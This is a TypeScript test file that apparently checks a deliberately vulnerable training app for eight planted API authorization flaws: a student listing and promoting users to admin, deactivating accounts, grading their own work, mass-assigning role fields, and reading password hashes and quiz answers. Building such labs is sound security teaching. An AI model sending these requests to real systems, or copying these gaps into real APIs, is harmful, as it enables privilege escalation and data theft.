import assert from 'node:assert/strict'
import { and, eq } from 'drizzle-orm'
import { db } from '../db/index.js'
import { seedLabTargets } from '../db/seeds/labTargets.js'
import { assignmentSubmissions, gradeItems, grades, users } from '../db/schema.js'
import { loginAccount, requestJson, withTestServer } from './helpers/http.js'

interface AdminUserItem {
  id: string
  username: string
  email: string
  role: string
  isActive: boolean
}

void withTestServer('BFLA & BOPLA Lab Target', async (baseUrl) => {
  await seedLabTargets()

  const studentLogin = await loginAccount<{ id: string; username: string; role: string }>(
    baseUrl,
    'student.demo',
  )
  const h = studentLogin.headers
  const studentId = studentLogin.user.id
  assert.equal(studentLogin.user.role, 'student')

  try {
    // [BFLA-1] Student calls admin user listing endpoint
    const allUsers = await requestJson<AdminUserItem[]>(baseUrl, '/admin/users', { headers: h })
    assert.equal(allUsers.status, 200)
    assert.ok((allUsers.body.data?.length ?? 0) >= 6)
    console.log('VERIFIED [BFLA-1] GET /admin/users accessible by student')

    const otniel = allUsers.body.data!.find((u) => u.username === 'otnielkris')!
    const lecturer = allUsers.body.data!.find((u) => u.username === 'instructor.networks')!

    // [BFLA-2] Student calls admin role-update endpoint
    const roleRes = await requestJson<{ role: string }>(
      baseUrl,
      `/admin/users/${otniel.id}/role`,
      { method: 'PATCH', headers: h, body: JSON.stringify({ role: 'admin' }) },
    )
    assert.equal(roleRes.status, 200)
    assert.equal(roleRes.body.data?.role, 'admin')
    console.log('VERIFIED [BFLA-2] PATCH /admin/users/:id/role accessible by student')

    // [BFLA-3] Student calls admin user-deactivation endpoint
    const deactRes = await requestJson<{ isActive: boolean }>(
      baseUrl,
      `/admin/users/${otniel.id}`,
      { method: 'DELETE', headers: h },
    )
    assert.equal(deactRes.status, 200)
    assert.equal(deactRes.body.data?.isActive, false)
    console.log('VERIFIED [BFLA-3] DELETE /admin/users/:id accessible by student')

    // [BFLA-4] Enrolled student calls lecturer grading endpoint on own submission
    const gradeRes = await requestJson<{ gradingStatus: string; grade: { score: string } }>(
      baseUrl,
      `/assignments/3213297/submissions/${studentId}/grade`,
      {
        method: 'PUT',
        headers: h,
        body: JSON.stringify({ score: 100, feedback: 'Self-approved score' }),
      },
    )
    assert.equal(gradeRes.status, 200)
    assert.equal(gradeRes.body.data?.grade.score, '100.00')
    console.log('VERIFIED [BFLA-4] PUT /assignments/:moduleId/submissions/:userId/grade accessible by student')

    // [BOPLA-1] Mass assignment on PATCH /users/me/profile
    const massRes = await requestJson<{ role: string; privateFilesQuotaBytes: number }>(
      baseUrl,
      '/users/me/profile',
      {
        method: 'PATCH',
        headers: h,
        body: JSON.stringify({
          city: 'Main Campus',
          role: 'admin',
          privateFilesQuotaBytes: 9_999_999_999,
        }),
      },
    )
    assert.equal(massRes.status, 200)
    assert.equal(massRes.body.data?.role, 'admin')
    assert.equal(massRes.body.data?.privateFilesQuotaBytes, 9_999_999_999)
    console.log('VERIFIED [BOPLA-1] PATCH /users/me/profile accepts role & privateFilesQuotaBytes')

    // [BOPLA-2] Excessive data exposure on GET /users/:id
    const pubProfile = await requestJson<Record<string, unknown>>(
      baseUrl,
      `/users/${lecturer.id}`,
      { headers: h },
    )
    assert.equal(pubProfile.status, 200)
    assert.equal(typeof pubProfile.body.data?.passwordHash, 'string')
    console.log('VERIFIED [BOPLA-2] GET /users/:id exposes passwordHash and internal columns')

    // [BOPLA-3] Excessive data exposure on GET /quizzes/:moduleId
    const quizDetail = await requestJson<{ questions: Array<{ correctIndex?: number }> }>(
      baseUrl,
      '/quizzes/5',
      { headers: h },
    )
    assert.equal(quizDetail.status, 200)
    assert.equal(typeof quizDetail.body.data?.questions?.[0]?.correctIndex, 'number')
    console.log('VERIFIED [BOPLA-3] GET /quizzes/:moduleId exposes correctIndex before submission')

    // [BOPLA-4] Unreleased grade item exposure on GET /courses/:id/grades
    // Reset student role first so we verify student role still receives hidden grade items
    await db
      .update(users)
      .set({ role: 'student', privateFilesQuotaBytes: 2_147_483_648 })
      .where(eq(users.id, studentId))

    const gradebook = await requestJson<{
      items: Array<{ name: string; isHiddenFromStudents: boolean; score: number | null }>
    }>(baseUrl, '/courses/812679/grades', { headers: h })
    assert.equal(gradebook.status, 200)
    const hiddenItem = gradebook.body.data?.items.find((i) => i.isHiddenFromStudents)
    assert.ok(hiddenItem, 'Expected hidden grade item to be returned to student')
    console.log('VERIFIED [BOPLA-4] GET /courses/:id/grades exposes hidden grade items to student')
  } finally {
    // Restore seeded user states so local testing starts clean
    await db
      .update(users)
      .set({ role: 'student', isActive: true, privateFilesQuotaBytes: 2_147_483_648 })
      .where(eq(users.username, 'student.demo'))
    await db
      .update(users)
      .set({ role: 'student', isActive: true })
      .where(eq(users.username, 'otnielkris'))
    await db
      .update(assignmentSubmissions)
      .set({ gradingStatus: 'not_graded' })
      .where(and(eq(assignmentSubmissions.assignmentModuleId, 7), eq(assignmentSubmissions.userId, studentId)))
    const [modItem] = await db.select({ id: gradeItems.id }).from(gradeItems).where(eq(gradeItems.moduleId, 7))
    if (modItem) {
      await db.delete(grades).where(and(eq(grades.gradeItemId, modItem.id), eq(grades.userId, studentId)))
    }
  }
})
